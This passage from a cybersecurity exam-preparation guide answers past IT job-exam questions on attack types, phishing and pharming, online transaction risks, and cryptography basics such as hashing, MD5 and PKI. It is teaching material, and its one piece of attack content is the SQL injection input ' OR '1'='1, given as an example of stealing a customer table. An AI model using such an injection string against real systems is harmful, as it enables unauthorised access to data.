| `Cross-Site Scripting` (XSS) | Plants a malicious script in a web page, which then runs in other visitors' browsers |
| `Brute-force` attack | Tries every possible password until one works |
| `Dictionary` attack | Tries a list of common words and leaked passwords instead of every combination |
| `Zero-day` attack | Uses a software flaw the vendor does not know about yet, so no patch exists |
| `Insider` threat | An employee or contractor misuses the access they legitimately have |

A simple way to remember them
```
   Attack the PERSON    ->  phishing, social engineering
   Attack the MACHINE   ->  malware, ransomware, zero-day
   Attack the NETWORK   ->  DoS / DDoS, man-in-the-middle
   Attack the WEB APP   ->  SQL injection, XSS
   Attack the PASSWORD  ->  brute force, dictionary attack
```

Points to note
- DoS and DDoS attack **availability**; phishing and MITM mostly attack **confidentiality**; SQL injection can attack all three.
- In the exam, do not just list names — give one line for each, as in the table above. A bare list of ten names scores less than five names with a short explanation.

### 12. 6 (b) In the case of data transaction over the internet, what are security and privacy risks? Show example each risk. 5 marks *[Ministry of Food Network/Website Manager 30.11.2022 (ET: BPSC)]*

Answer: When data moves over the internet (online payment, login, form submission), the main risks are eavesdropping, man-in-the-middle attacks, phishing and fake sites, data breaches on the server, identity theft and fraud (security risks), and tracking, over-collection and misuse or sale of personal data (privacy risks). Each one can be shown with a simple example.

Security risks

| Risk | What happens | Example |
|---|---|---|
| Eavesdropping (sniffing) | An attacker reads data travelling on the network | On free café Wi-Fi, a hacker captures a password sent to an `http://` (not https) site |
| Man-in-the-middle (MITM) | Attacker sits between user and server, reads or changes data | A fake Wi-Fi hotspot changes the receiver's account number in a money transfer |
| Phishing / fake website | User is tricked into giving login or card details | An SMS says "your bKash account is blocked, click here", and the link opens a fake login page |
| Data breach on the server | Hackers break into the company's database | An online shop's customer table with card numbers is stolen and sold |
| Identity theft and fraud | Stolen details are used to buy or transfer money | A stolen card number is used for online shopping abroad |
| Malware on the device | Keyloggers or banking trojans steal what the user types | A pirated app installs a keylogger that records the internet banking password |
| Replay / session hijacking | Attacker reuses a captured session cookie or request | A stolen session cookie lets the attacker stay logged in as the user |

![A man-in-the-middle attack, where the attacker intercepts and may alter the traffic passing between two parties who believe they are talking directly to each other](images/mitm-attack-gfg.jpg)

*A man-in-the-middle attack on an online transaction.*

Privacy risks

| Risk | What happens | Example |
|---|---|---|
| Tracking cookies and profiling | Sites follow your activity to build a profile | After searching for a phone, ads for that phone follow you on every site |
| Over-collection of data | More data is taken than the transaction needs | A shopping app asks for contacts and location to sell a T-shirt |
| Sharing or selling data | Data goes to third parties without consent | A site sells customers' phone numbers to marketing companies, causing spam calls |
| Data retention | Data is kept longer than needed and leaks later | Old order records with addresses leak years later |

How to reduce the risks
- Use `HTTPS` (TLS encryption) and check the lock icon; avoid public Wi-Fi for payments or use a VPN.
- Use OTP / multi-factor authentication and never share PIN or OTP.
- Shops should encrypt stored data, follow PCI DSS for cards, and patch servers.
- Read privacy settings, block third-party cookies, and give only needed data.

Points to note
- Security risk = data is stolen or changed. Privacy risk = data is used in ways the user did not agree to.
- Encryption protects data in transit; it does not stop a phishing site the user visits by choice.

### 13. 7. (a) Briefly describe the relationship among threat, vulnerability, and attack. Give examples. *[BPSC (Security Services Division) Assistant Maintenance Engineer 15.12.2021 (ET: N/A)]*

Answer: A vulnerability is a weakness in a system. A threat is anything that could use (exploit) that weakness to cause harm. An attack is the actual action in which a threat agent exploits the vulnerability. So: a threat exploits a vulnerability, and when it really happens, it is an attack.

The three terms
- `Vulnerability`: a weakness or flaw in software, hardware, settings or people. Example: a web form that does not check its input.
- `Threat`: a possible danger that can exploit a vulnerability. It may be a person (hacker), malware, or even an accident or a flood. Example: a hacker who knows SQL injection.
- `Attack`: a real, deliberate attempt to break security by exploiting a vulnerability. Example: the hacker types `' OR '1'='1` into the form and reads the customer table.

How they are related

```
 Threat agent  ---exploits--->  Vulnerability  ---results in--->  Attack  --->  Harm (loss of C, I or A)
 (hacker, malware)              (weak point)                      (actual event)
```

- A vulnerability alone does no harm. It needs a threat.
- A threat alone does no harm. It needs a vulnerability to use.
- When a threat actually uses a vulnerability, an attack happens.
- Security controls (patches, firewalls, training) remove vulnerabilities or block threats, so attacks fail.

Examples

| Vulnerability | Threat | Attack |
|---|---|---|
| Unpatched Windows SMB flaw | Ransomware worm | WannaCry encrypts the files (2017) |
| Weak password "123456" | Password cracker | Brute-force login to the account |
| No input validation on a web form | Hacker | SQL injection steals data |
| Staff not trained | Phisher | Phishing email steals login details |
| Server room with no lock | Thief | Server is stolen |

Points to note
- Risk is the chance that a threat exploits a vulnerability, times the damage: Risk = Threat x Vulnerability x Impact.
- Not every threat becomes an attack, and not every attack succeeds. It depends on how weak the system is and what controls are in place.

## Social Engineering Attacks (Phishing & Pharming) (5)

   DNS poisoning, drawn
   ![A DNS spoofing attack: the attacker injects a forged DNS response so the victim's browser resolves a legitimate domain name to the attacker's IP address](images/dns-spoofing-gfg.png)

   *The attacker races the real DNS server with a forged reply, or poisons the resolver's cache directly. The victim types the correct address, gets the attacker's IP back, and lands on a cloned site while the address bar still shows the right name. Defences: **DNSSEC** (signed responses), randomised source ports and query IDs, short cache lifetimes, and HTTPS with certificate checking so the clone cannot present a valid certificate. (Diagram: GeeksforGeeks, "DNS Spoofing or DNS Cache Poisoning".)*

### 1. What is a phishing attack? Explain its types and discuss methods to prevent it. *[Combined Bank Officer (IT) 09.05.2026 debug it (ET: N/A)]*

Answer: Phishing is a social engineering attack in which the attacker impersonates a trusted entity — a bank, a colleague, a service provider — to trick the victim into revealing credentials, card details or installing malware.

   Types of phishing
   - Email phishing — a mass email pretending to be from a bank, asking the user to "verify" the account through a fake link.
   - Spear phishing — targeted at one specific person, using details gathered about them so the message looks personal and credible.
   - Whaling — spear phishing aimed at senior executives (CEO, CFO), usually to authorise a fraudulent payment.
   - Smishing — phishing over SMS, common in Bangladesh with fake bKash and prize messages.
   - Vishing — voice phishing over a phone call, the caller posing as bank security staff asking for an OTP.
   - Clone phishing — a real email the victim received earlier is copied, with the attachment or link replaced by a malicious one.
   - Pharming — DNS is poisoned so that even a correctly typed address leads to a fake site.
   - Angler phishing — fake customer-support accounts on social media that intercept complaints.

   Prevention methods

   Technical
   - Email filtering with SPF, DKIM and DMARC to block spoofed sender domains.
   - Multi-factor authentication — a stolen password alone becomes useless.
   - Web filtering and safe browsing to block known phishing URLs.
   - Anti-malware and endpoint protection on every machine.
   - HTTPS and certificate checking — verify the padlock and the actual domain name.

   Human
   - Regular awareness training and simulated phishing tests — the single most effective control, because phishing targets people, not systems.
   - Verify through a second channel — never act on an email request for payment or credentials without calling the requester on a known number.
   - Check the sender address and the link target carefully, not just the display text.
   - Never share OTP, PIN or password — no genuine bank ever asks for these.

   Organisational
   - Clear reporting procedure, incident response plan, and least-privilege access so a compromised account causes limited damage.

   How ARP poisoning works
   ![An ARP spoofing attack: the attacker sends forged ARP replies claiming the gateway's IP belongs to the attacker's MAC address, so the victim's traffic is sent to the attacker instead of the router](images/arp-spoofing-gfg.png)

   *ARP has no authentication — a host believes any ARP reply it receives. The attacker exploits that by broadcasting fake replies: "the router's IP is at **my** MAC". The victim updates its ARP cache, and from that moment every packet bound for the internet goes through the attacker first. Defences: **Dynamic ARP Inspection** with DHCP snooping, static ARP entries for critical hosts, port security, and encryption so that intercepted traffic is useless. (Diagram: GeeksforGeeks, "ARP Spoofing".)*

   What a phishing attack looks like
   ![A phishing attack: a fraudulent email or page imitating a trusted organisation tricks the user into handing over credentials or card details](images/phishing-gfg.webp)

   *Phishing is **social engineering, not a software flaw** — it attacks the person, not the system. Types: bulk **email phishing**; **spear phishing** aimed at one named individual; **whaling** aimed at executives; **smishing** by SMS and **vishing** by phone; **clone phishing**, a copy of a real message with the link swapped. Prevention: user training, SPF/DKIM/DMARC, link and attachment filtering, **MFA** (so a stolen password alone is useless), and a simple rule — never follow a link to log in, type the address yourself. (Diagram: GeeksforGeeks, "Phishing in Cyber Security".)*

### 2. Briefly explain phishing attack and denial-of-service (DoS) attack. *[BPSC (Ministry of Food) Network/Website Manager (CSE) 21.05.2025 CMPCT 1341 (ET: N/A)]*

Answer:

   Phishing attack
   - A social engineering attack in which the attacker impersonates a trusted organisation to trick the victim into revealing credentials, card details or OTP, or into installing malware.
   - Delivered by email, SMS (smishing), phone call (vishing) or social media.
   - Typical form: an email appearing to come from a bank saying "your account will be suspended — click here to verify", leading to a fake login page that captures the password.
   - Prevention: multi-factor authentication, email filtering with SPF/DKIM/DMARC, staff awareness training, verification through a second channel, and never sharing an OTP.

   Denial of Service (DoS) attack
   - An attack that makes a service unavailable to legitimate users by exhausting its bandwidth, CPU, memory or connection table.
   - Methods: SYN flood (half-open connections fill the table), UDP flood, ICMP flood, Ping of Death, and application-layer HTTP floods.
   - DDoS is the distributed form, launched from thousands of compromised machines forming a botnet, which makes it far harder to block.
   - Prevention: rate limiting, firewall and IPS filtering, DDoS scrubbing services, CDN, SYN cookies, and over-provisioned bandwidth.

   Key difference between them
   - Phishing targets the PERSON to steal information; DoS targets the SYSTEM to deny availability. Phishing breaches confidentiality, DoS breaches availability — two different corners of the CIA triad.

   Two very different attacks
   ![Phishing: a fake message imitating a trusted sender persuades the victim to reveal credentials](images/phishing-gfg.webp)

   ***Phishing** tricks a **person** into giving up credentials — it costs the attacker nothing and bypasses every technical control. **DoS** overwhelms a **system** so that genuine users cannot reach it. One targets trust, the other capacity. (Diagram: GeeksforGeeks, "Phishing in Cyber Security".)*

### 3. (b) Distinguish between phishing and pharming. Give examples to explain. *[BPSC Sub-Assistant Engineer (Ministry of Agriculture) 2021 CMPCT 801 (ET: N/A)]*

Answer: Both send the victim to a fake website to steal credentials, but they differ in HOW the victim gets there.

    | Point | Phishing | Pharming |
    |---|---|---|
    | Method | Tricks the user into clicking a malicious link | Redirects the user even when they type the correct address |
    | User action required | Yes — the victim must click something | No — the victim does nothing wrong |
    | Attack vector | Email, SMS, phone call, social media | DNS cache poisoning, compromised DNS server, altered hosts file |
    | Scale | One message reaches one inbox at a time | One poisoned DNS server redirects thousands of users at once |
    | URL in the address bar | Usually a slightly wrong domain, which a careful user may spot | The CORRECT domain, so nothing looks suspicious |
    | Detection by the user | Possible, by checking the link and sender | Almost impossible without checking the certificate |
    | Primary defence | Awareness, email filtering, MFA | DNSSEC, secure DNS, HTTPS certificate validation |
    | Danger level | Lower — depends on the user falling for it | Higher — the user cannot detect it by care alone |

    Examples

    Phishing
    - An email arrives appearing to come from a bank: "Your account will be suspended within 24 hours. Click here to verify." The link points to `www.dutch-bang1a.com` (with a digit "1" replacing the "l"). A careful user would notice the wrong domain.

    Pharming
    - The DNS resolver used by an office is poisoned. An employee correctly types `www.dutchbanglabank.com` in the browser, and the address bar shows exactly that — but the DNS answer points to the attacker's server, so a perfect replica of the login page appears. Nothing in the URL looks wrong.

    - Common defence for both: always check for HTTPS and a valid certificate. A pharming site cannot produce a certificate that a browser will accept for the real domain, so a certificate warning is the last line of defence.

   Phishing beside pharming
   ![A phishing attack using a fraudulent message to lure the victim to a fake site](images/phishing-gfg.webp)

   ***Phishing** needs the victim to **click** — a fake email with a link to a cloned bank site. **Pharming** needs no click at all: the attacker poisons DNS or the local hosts file, so typing the correct address still lands the victim on the fake site. Phishing attacks the user's judgement; pharming attacks the name resolution underneath. (Diagram: GeeksforGeeks, "Phishing in Cyber Security".)*

### 4. Phishing attack এর মাধ্যমে কীভাবে attack করা হয়। উহার কারণে কি ক্ষতি হতে পারে? *[NESCO Junior Assistant Manager (ICT) 2021 CMPCT 913 (ET: BUET)]*

Answer:

    (a) How a phishing attack is carried out
    - Step 1 — Preparation. The attacker registers a look-alike domain and builds a pixel-perfect copy of a real login page.
    - Step 2 — Bait. A message is sent by email, SMS or social media, impersonating a bank, employer or service provider, and creating urgency: "Your account will be blocked", "You have won a prize", "Verify immediately".
    - Step 3 — Hook. The victim clicks the link and reaches the fake page, or opens an attachment carrying malware.
    - Step 4 — Harvest. The victim enters username, password, card number or OTP, which goes straight to the attacker.
    - Step 5 — Exploit. The attacker logs into the real account, transfers money, or uses the credentials elsewhere because people reuse passwords.
    - Often the fake page then redirects to the genuine site, so the victim suspects nothing.

    (b) Damage it can cause

    To an individual
    - Direct financial loss from unauthorised transfers and card use.
    - Identity theft — loans and accounts opened in the victim's name.
    - Loss of personal data, photographs and private messages, sometimes leading to blackmail.
    - Account takeover of email, which then unlocks every other account through password reset.

    To an organisation
    - Large financial fraud, especially through Business Email Compromise where a finance officer is tricked into paying a fake invoice.
    - Data breach of customer records, with regulatory penalties.
    - Ransomware entry — most ransomware infections begin with a phishing email.
    - Reputational damage and loss of customer trust.
    - Operational disruption and incident response cost.
    - Legal liability under data protection rules.

    Prevention
    - Multi-factor authentication, staff awareness training with simulated phishing, email filtering with SPF/DKIM/DMARC, verifying any payment request through a second channel, and never sharing an OTP or PIN with anyone.

   Sitting in the middle
   ![A man-in-the-middle attack, where the attacker intercepts and may alter the traffic passing between two parties who believe they are talking directly to each other](images/mitm-attack-gfg.jpg)

   *In a MitM attack the attacker relays the conversation, so both sides believe the connection is direct. Entry routes: ARP spoofing on a LAN, a rogue Wi-Fi access point, DNS poisoning, or a fake certificate. Prevention: **end-to-end encryption (TLS)** with proper certificate validation and HSTS, avoiding open Wi-Fi or using a VPN over it, certificate pinning in apps, and DAI plus DHCP snooping on the switch. (Diagram: GeeksforGeeks, "Man in the Middle Attack".)*

   ফিশিং কীভাবে কাজ করে
   ![A phishing message impersonating a trusted organisation to steal the victim's credentials](images/phishing-gfg.webp)

   *আক্রমণকারী বিশ্বাসযোগ্য প্রতিষ্ঠানের (ব্যাংক, অফিস, কুরিয়ার) ছদ্মবেশে ইমেইল বা SMS পাঠায়, তাতে থাকে নকল ওয়েবসাইটের লিংক। ব্যবহারকারী সেখানে ইউজারনেম-পাসওয়ার্ড বা কার্ডের তথ্য দিলে তা সরাসরি আক্রমণকারীর কাছে চলে যায়। ক্ষতি — অ্যাকাউন্ট দখল, আর্থিক ক্ষতি, প্রতিষ্ঠানের নেটওয়ার্কে প্রবেশ (ransomware-এর প্রথম ধাপ প্রায়ই phishing), এবং সুনামহানি। (Diagram: GeeksforGeeks, "Phishing in Cyber Security".)*

### 5. What is Phishing? Describe different type of phishing attack *[Sonali Bank Assistant Database Administrator 09.01.2026]*

Answer: Phishing is a cyber attack in which the attacker pretends to be a trusted person or organisation, such as a bank, to trick people into giving secret information (password, OTP, card number) or installing malware.

How it works
```
Attacker sends a fake message ("Your account will be closed, click here")
        |
        v
Victim clicks the link and sees a fake page that looks like the bank's site
        |
        v
Victim types user ID, password, OTP
        |
        v
Attacker uses them to log in and steal money or data
```

![Phishing methods: a malicious file carries malware, a fake Wi-Fi hotspot allows data interception, a fake social profile gains trust to collect information, and a fake link leads to a phishing website for credential theft](images/phishing-gfg.webp)

*Common ways a phishing attack reaches the victim.*

Types of phishing attack

| Type | How it is done | Example |
|---|---|---|
| Email phishing | The same fake email goes to thousands of people | "Verify your account within 24 hours" |
| Spear phishing | Aimed at one person or group, using their real details | A mail to a bank's system admin with his name and project |
| Whaling | Spear phishing against top people (CEO, MD, CFO) | A fake letter from a regulator asking for a payment |
| Smishing | Through SMS or chat messages | "You won a prize, click the link" |
| Vishing | Through a voice call | A caller says he is from the bank and asks for the OTP |
| Clone phishing | A copy of a real email, with the link or file changed | "Resending the invoice", now with malware |
| Angler phishing | A fake customer-care account on social media | A fake bank page replies to your complaint |
| Quishing | Through a QR code | A fake payment QR code pasted on a shop wall |
| Pharming | The victim is sent to a fake site even after typing the right address | DNS settings of the router are changed |

Signs of a phishing message
- It creates hurry or fear.
- The sender address or link has a small spelling change, such as `paypa1.com`.
- It asks for a password, PIN or OTP. A real bank never asks for these.

Points to note
- Phishing is a social engineering attack. It attacks the person, not the computer.
- Spear phishing is more dangerous than email phishing, because the message looks personal and real.
- Pharming needs no click on a fake link, so some books count it as a separate attack.

# Cryptography (37)

## 1. Write the differences among encryption, hashing, and digital signatures. Mention their uses in cybersecurity. *[NPCBL Sub-Assistant Engineer (Cyber Security Analyst) 11.07.2026 (ET: N/A)]*

Answer:

   | Point | Encryption | Hashing | Digital Signature |
   |---|---|---|---|
   | Direction | Two-way, reversible | One-way, irreversible | One-way verification |
   | Key used | Symmetric or asymmetric key | No key | Sender's PRIVATE key to sign, PUBLIC key to verify |
   | Output | Ciphertext, size varies | Fixed-length digest | A signature block attached to the message |
   | Main goal | Confidentiality | Integrity | Authentication, integrity and non-repudiation |
   | Can the original be recovered | Yes, with the key | Never | Not applicable — the message travels alongside |
   | Algorithms | AES, RSA, 3DES | SHA-256, MD5, bcrypt | RSA, DSA, ECDSA |

   How a digital signature COMBINES the other two
   - The sender hashes the message → gets a digest.
   - The sender encrypts that digest with their PRIVATE key → this is the signature.
   - The receiver decrypts the signature with the sender's PUBLIC key → recovers the digest.
   - The receiver independently hashes the received message and compares the two digests.
   - If they match, the message is unaltered (integrity) and it genuinely came from the holder of the private key (authentication and non-repudiation).

   Uses in cybersecurity

   Encryption
   - HTTPS/TLS for web traffic, VPN tunnels, full-disk encryption, encrypted databases, end-to-end messaging.

   Hashing
   - Password storage (with salt), file integrity checking and malware detection, blockchain block linking, HMAC for message authentication, digital forensics evidence integrity.

   Digital signatures
   - SSL/TLS certificates, signed software updates (so malware cannot masquerade as an update), e-tendering and e-GP documents, legally binding electronic contracts, and blockchain transactions.

   Three different tools
   ![A hash function reducing any input to a fixed-size digest](images/hash-function-gfg.webp)

   ***Encryption** — reversible with a key, protects **confidentiality**. **Hashing** — irreversible, protects **integrity** and stores passwords. **Digital signature** — a hash of the message encrypted with the sender's private key; provides **authentication, integrity and non-repudiation** together. In banking: encryption secures the channel and stored card data, hashing stores PINs and verifies files, signatures authorise transactions and sign documents. (Diagram: GeeksforGeeks, "Hash Functions".)*

   ![A digital signature being created by hashing the message and encrypting the hash with the sender's private key, then verified by the receiver with the sender's public key](images/digital-signature-gfg.webp)

   *Note the order in a signature: **hash first, then encrypt the hash** — signing the whole message with a slow asymmetric algorithm would be impractical. (Diagram: GeeksforGeeks, "Digital Signatures".)*

## 2. What is Encryption? What are the types? Explain the role of Encryption in security. *[Senior Officer (IT) (Job ID: 10225) 22.05.2026 (ET: N/A)]*

Answer:

   (a) Encryption
   - The process of converting plaintext into ciphertext using an algorithm and a key, so that only someone with the correct key can read it.

   (b) Types

   By key structure
   - Symmetric encryption — one shared secret key for both encryption and decryption. Fast, ideal for bulk data. Examples: AES, DES, 3DES, Blowfish. Problem: securely distributing the key.
   - Asymmetric encryption — a public key encrypts and a private key decrypts. Solves key distribution and enables digital signatures. Slow, so it is used only on small data. Examples: RSA, ECC, Diffie-Hellman.

   By data state
   - Encryption at rest — stored data: full-disk encryption, database column encryption.
   - Encryption in transit — data moving over a network: TLS/HTTPS, VPN.
   - End-to-end encryption — only the two endpoints can read it; even the service provider cannot. WhatsApp, Signal.

   By operation
   - Block cipher — encrypts fixed-size blocks (AES uses 128-bit blocks).
   - Stream cipher — encrypts one bit or byte at a time (RC4, ChaCha20).

   (c) Role of encryption in security
   - Confidentiality — the primary role. Intercepted data is unreadable.
   - Integrity — combined with hashing (as in AES-GCM), it detects tampering.
   - Authentication — digital certificates prove a server's identity in HTTPS.
   - Non-repudiation — a digital signature proves who sent a message and prevents them denying it.
   - Regulatory compliance — PCI DSS, GDPR and the Bangladesh Bank ICT Security Guideline all mandate encryption of sensitive data.
   - Safe communication over untrusted networks — makes public Wi-Fi and the open internet usable for banking.
   - Protection after a breach — encrypted stolen data is worthless to the attacker.

   - Limitation to state: encryption protects DATA, not the endpoints. Weak key management, stolen keys and compromised devices defeat it entirely.

## 3. Explain the concepts of encryption and decryption with an example. *[Combined Bank Officer (IT) 09.05.2026 debug it (ET: N/A)]*

Answer:
   - Encryption converts readable data (plaintext) into an unreadable form (ciphertext) using an algorithm and a key.
   - Decryption reverses that process, converting ciphertext back to plaintext with the correct key.

   ```
   Plaintext  --[Encryption algorithm + Key]-->  Ciphertext
   Ciphertext --[Decryption algorithm + Key]-->  Plaintext
   ```

   Simple example — Caesar cipher with a shift of 3
   - Plaintext: `HELLO`
   - Encryption: each letter moves 3 places forward → `KHOOR`
   - Anyone intercepting sees only `KHOOR`, which is meaningless.
   - Decryption: each letter moves 3 places back → `HELLO`

   Real-world example — online banking
   - The customer types their password on the bank's HTTPS page.
   - The browser encrypts it with a session key before it leaves the machine.
   - It travels the internet as ciphertext, so anyone sniffing the network sees only random bytes.
   - The bank's server decrypts it with the same session key and verifies it.

   Two types
   - Symmetric — one key both encrypts and decrypts. Fast, used for bulk data. AES, DES.
   - Asymmetric — a public key encrypts and a private key decrypts. Slower, but solves key distribution. RSA, ECC.
   - HTTPS uses both: asymmetric encryption to exchange a session key, then symmetric encryption for the actual data.

## 4. What is social engineering? What is hashing? How is it different from encryption? *[Combined Bank Officer (IT) 03.01.2026 debug it (ET: N/A)]*

Answer:

   (a) Social engineering
   - The art of manipulating PEOPLE into revealing confidential information or performing actions that compromise security. It attacks human psychology rather than technology.
   - Techniques: phishing, vishing (phone), smishing (SMS), pretexting (inventing a scenario), baiting (a malware-loaded USB left in a car park), tailgating (following someone through a secure door), and quid pro quo.
   - It exploits trust, fear, urgency, authority and curiosity.
   - Defence: awareness training, verification through a second channel, strict procedures for payment and credential requests, and multi-factor authentication.

   (b) Hashing
   - A one-way mathematical function that converts input of any size into a fixed-length string called a hash or digest.
   - Properties: deterministic (same input always gives the same hash), fast to compute, infeasible to reverse, collision resistant, and exhibiting the avalanche effect (a one-bit change in input completely changes the output).
   - Algorithms: MD5 (128-bit, broken), SHA-1 (160-bit, deprecated), SHA-256 and SHA-512 (secure), bcrypt and Argon2 (designed for passwords).
   - Uses: password storage, file integrity verification, digital signatures, blockchain.

   (c) Difference from encryption

   | Point | Hashing | Encryption |
   |---|---|---|
   | Reversible | No | Yes, with the key |
   | Key needed | No | Yes |
   | Output size | Fixed | Varies with input |
   | Goal | Integrity | Confidentiality |
   | Example use | Storing a password | Sending a secret message |

   What a hash does
   ![A hash function producing a fixed-length digest from an input of any size](images/hash-function-gfg.webp)

   ***Social engineering** is manipulating people rather than machines — phishing, pretexting, baiting, tailgating. **Hashing** turns data of any size into a fixed-length digest by a one-way function. It differs from encryption in that there is **no key and no way back**: you can only hash a fresh input and compare the two digests. (Diagram: GeeksforGeeks, "Hash Functions".)*

## 5. How many bits MD5 encryption? *[BARI Assistant Maintenance Engineer 15.11.2025 CMPCT 1451 (ET: N/A)]*

Answer: **MD5 produces a 128-bit hash value (16 bytes)**, usually written as **32 hexadecimal characters**.

   First, a correction of terms
   - MD5 is a **hash function**, not encryption. Encryption is **two-way** — what is encrypted can be decrypted with the key. Hashing is **one-way**: there is no key and no way back.
   - MD5 stands for **Message Digest algorithm 5**, designed by Ron Rivest in 1991.

   What a hash function does
   - It takes an input of **any length** and produces an output of **fixed length** — always 128 bits for MD5, whether the input is one letter or a one-gigabyte file.
   - Properties a good hash must have:
     - **One-way** — the input cannot be recovered from the digest.
     - **Deterministic** — the same input always gives the same digest.
     - **Avalanche effect** — changing one bit of the input changes about half the output bits.
     - **Collision resistant** — it should be infeasible to find two inputs with the same digest.
   ```
   MD5("hello")  = 5d41402abc4b2a76b9719d911017c592
   MD5("Hello")  = 8b1a9953c4611296a827abf8c47804d7
                   ^ one capital letter changed - the whole digest is different
   ```

   Comparison of hash sizes

| Algorithm | Output size | Hex characters | Status |
|---|---|---|---|
| **MD5** | **128 bits** | 32 | **Broken** — collisions found in 2004 |
| SHA-1 | 160 bits | 40 | Deprecated — a real collision was demonstrated in 2017 |
| SHA-256 | 256 bits | 64 | Secure, the current default |
| SHA-512 | 512 bits | 128 | Secure |
| bcrypt / Argon2 | variable | — | Designed specifically for passwords (deliberately slow) |

   Why MD5 must not be used for security
   - A **collision** means two different inputs with the same digest. For MD5 these can now be produced in seconds on an ordinary computer, which destroys its value for signatures and certificates: a signature on a safe document would also be valid on a malicious one.
   - MD5 is also far too **fast** for password storage — a GPU can test billions of guesses per second. Passwords need a deliberately slow algorithm such as **bcrypt** or **Argon2**, with a **salt**.

   Where MD5 is still acceptable
   - Non-security uses only: a checksum to detect **accidental** file corruption after a download or a copy.

   Points to note
   - The number asked for is **128 bits**. Add "and MD5 is hashing, not encryption" — that single sentence usually earns the extra mark.

## 6. What type of key used for decrypt message of PKI? *[BARI Assistant Maintenance Engineer 10.05.2024 CMPCT 1462 (ET: N/A)]*

Answer: In PKI, a message is decrypted with the **receiver's PRIVATE key**.

   How the key pair works
   - Each party holds a mathematically linked **pair** of keys: a **public key** published to everyone, and a **private key** that never leaves its owner.
   - Whatever one key locks, **only the other key of the same pair can unlock**. Knowing the public key does not let anyone compute the private key.
   - So the sender encrypts with the **receiver's public key**, and only the receiver — the one holding the matching private key — can open it.

| Operation | Key used | Whose key | What it gives |
|---|---|---|---|
| **Encrypt a message** | public key | the **receiver's** | confidentiality |
| **Decrypt a message** | **private key** | the **receiver's** | confidentiality |
| **Create a digital signature** | private key | the **sender's** | authentication, non-repudiation |
| **Verify a digital signature** | public key | the **sender's** | authentication, integrity |

   The reversal that trips most students
   ```
   ENCRYPTION  uses the RECEIVER'S keys   (public to lock, private to unlock)
   SIGNING     uses the SENDER'S keys     (private to sign, public to verify)
   ```
   - The logic is simple once stated: for secrecy only the receiver may open it, so the receiver's private key must be needed. For proof of origin only the sender could have made it, so the sender's private key must be used.

   The components of PKI

| Component | Role |
|---|---|
| **Certificate Authority (CA)** | the trusted third party that issues and signs digital certificates |
| **Registration Authority (RA)** | verifies the applicant's identity before the CA issues a certificate |
| **Digital certificate (X.509)** | binds a public key to a verified identity; contains the subject, the public key, the validity dates and the CA's signature |
| **Certificate Revocation List (CRL) / OCSP** | the list of certificates cancelled before their expiry date |
| **Key repository** | the directory where public keys and certificates are published |

   Why the CA is necessary
   - Without it, an attacker could simply publish their own public key under your name. The certificate, signed by a CA the receiver already trusts, is what proves a public key really belongs to who it claims to.

   Points to note
   - In practice the public key is **not** used on the whole message. It encrypts a short random **session key**, and that session key encrypts the data with a fast symmetric cipher such as AES. This is **hybrid cryptography**, and it is how TLS works.

   Which key opens it
   ![Public key infrastructure encryption, where the public key encrypts and the matching private key decrypts](images/public-key-encryption-gfg.jpg)

   *In PKI a message is decrypted with the **recipient's private key** — the one key that never leaves its owner. The public key, distributed inside a certificate signed by a CA, is only ever used to encrypt or to verify a signature. (Diagram: GeeksforGeeks, "Public Key Encryption".)*

## 7. 6.2 Explain the operational difference between Hashing and Encryption. *[Bangladesh Bank Senior Officer (IT), Grade-9 (Job ID-25104) 2024 (ET: N/A)]*

Answer: Operationally, encryption is designed to be UNDONE and hashing is designed never to be undone.

   | Aspect | Encryption | Hashing |
   |---|---|---|
   | Operation | Plaintext → ciphertext → plaintext | Input → digest, and stops there |
   | Reversibility | Reversible with the correct key | Mathematically irreversible |
   | Key | Required | None |
   | Output size | Proportional to input | Always fixed (SHA-256 → 256 bits, whatever the input) |
   | Determinism | Same input may give different ciphertext, if a random IV is used | Same input always gives the identical digest |
   | Security goal | Confidentiality | Integrity |
   | Verification method | Decrypt and read | Re-hash and compare digests |

   Operational example — how each is used at a bank
   - Encryption: a customer's account number stored in the database is encrypted. When the application needs it, it decrypts it with the key and displays it. The original value must be recoverable.
   - Hashing: the customer's login password is hashed with a salt. When they log in, the entered password is hashed the same way and the digests are compared. The bank never stores or recovers the actual password — even a full database theft does not reveal it.

   - The design rule that follows: if you need the original value back, encrypt. If you only ever need to CHECK a value, hash.

   The operational difference
   ![A hash function mapping any input to a fixed-size output that cannot be reversed](images/hash-function-gfg.webp)

   *Three practical differences: **reversibility** (encryption yes, hashing no), **output length** (encryption grows with the input, a hash is always the same size), and **purpose** (encryption protects confidentiality, hashing protects integrity and stores passwords). (Diagram: GeeksforGeeks, "Hash Functions".)*

## 8. Distinguish between Symmetric Encryption and Asymmetric Encryption. Give some examples of encryption algorithm. What are the different types of ciphers in cryptography? What are the factors to be considered for cryptographic strength? *[Rupali Bank Ltd. Assistant Network Engineer 04.11.2023 CMPCT 533 (ET: MIST)]*

Answer:

    (a) Symmetric vs Asymmetric

    | Point | Symmetric | Asymmetric |
    |---|---|---|
    | Keys | ONE shared secret key | A PAIR — public and private |
    | Encrypt / decrypt | Same key for both | Public encrypts, private decrypts |
    | Speed | Very fast | 100-1000 times slower |
    | Key distribution | Difficult — the secret must be shared safely | Easy — the public key is published |
    | Number of keys for n users | `n(n−1)/2` | `2n` |
    | Key length for equivalent security | 128-256 bits | 2048-4096 bits (RSA) |
    | Digital signature support | No | Yes |
    | Best for | Bulk data encryption | Key exchange, signatures, small data |
    | Examples | AES, DES, 3DES, Blowfish, RC4 | RSA, ECC, Diffie-Hellman, DSA, ElGamal |

    (b) Example algorithms
    - Symmetric: AES (128/192/256-bit, the current standard), DES (56-bit, broken), 3DES (deprecated), Blowfish, Twofish, ChaCha20.
    - Hash (no key): SHA-256, SHA-512, MD5, bcrypt, Argon2.

    (c) Types of cipher

    By technique
    - Substitution cipher — each element is replaced by another. Caesar, Vigenère, monoalphabetic.
    - Transposition cipher — elements are rearranged, not replaced. Rail fence, columnar transposition.
    - Product cipher — combines both, which is what modern block ciphers do.

    By unit of operation
    - Block cipher — encrypts fixed-size blocks (AES: 128-bit blocks). Modes: ECB, CBC, CTR, GCM.
    - Stream cipher — encrypts one bit or byte at a time (RC4, ChaCha20). Faster, used where data arrives continuously.

    Classical vs modern
    - Classical ciphers (Caesar, Playfair, Hill, Vigenère) are all broken by frequency analysis; modern ones (AES, RSA, ECC) rely on computational hardness instead.

    (d) Factors affecting cryptographic strength
    - Key length — the most important factor; each extra bit doubles brute-force effort (AES-128 needs 2¹²⁸ attempts).
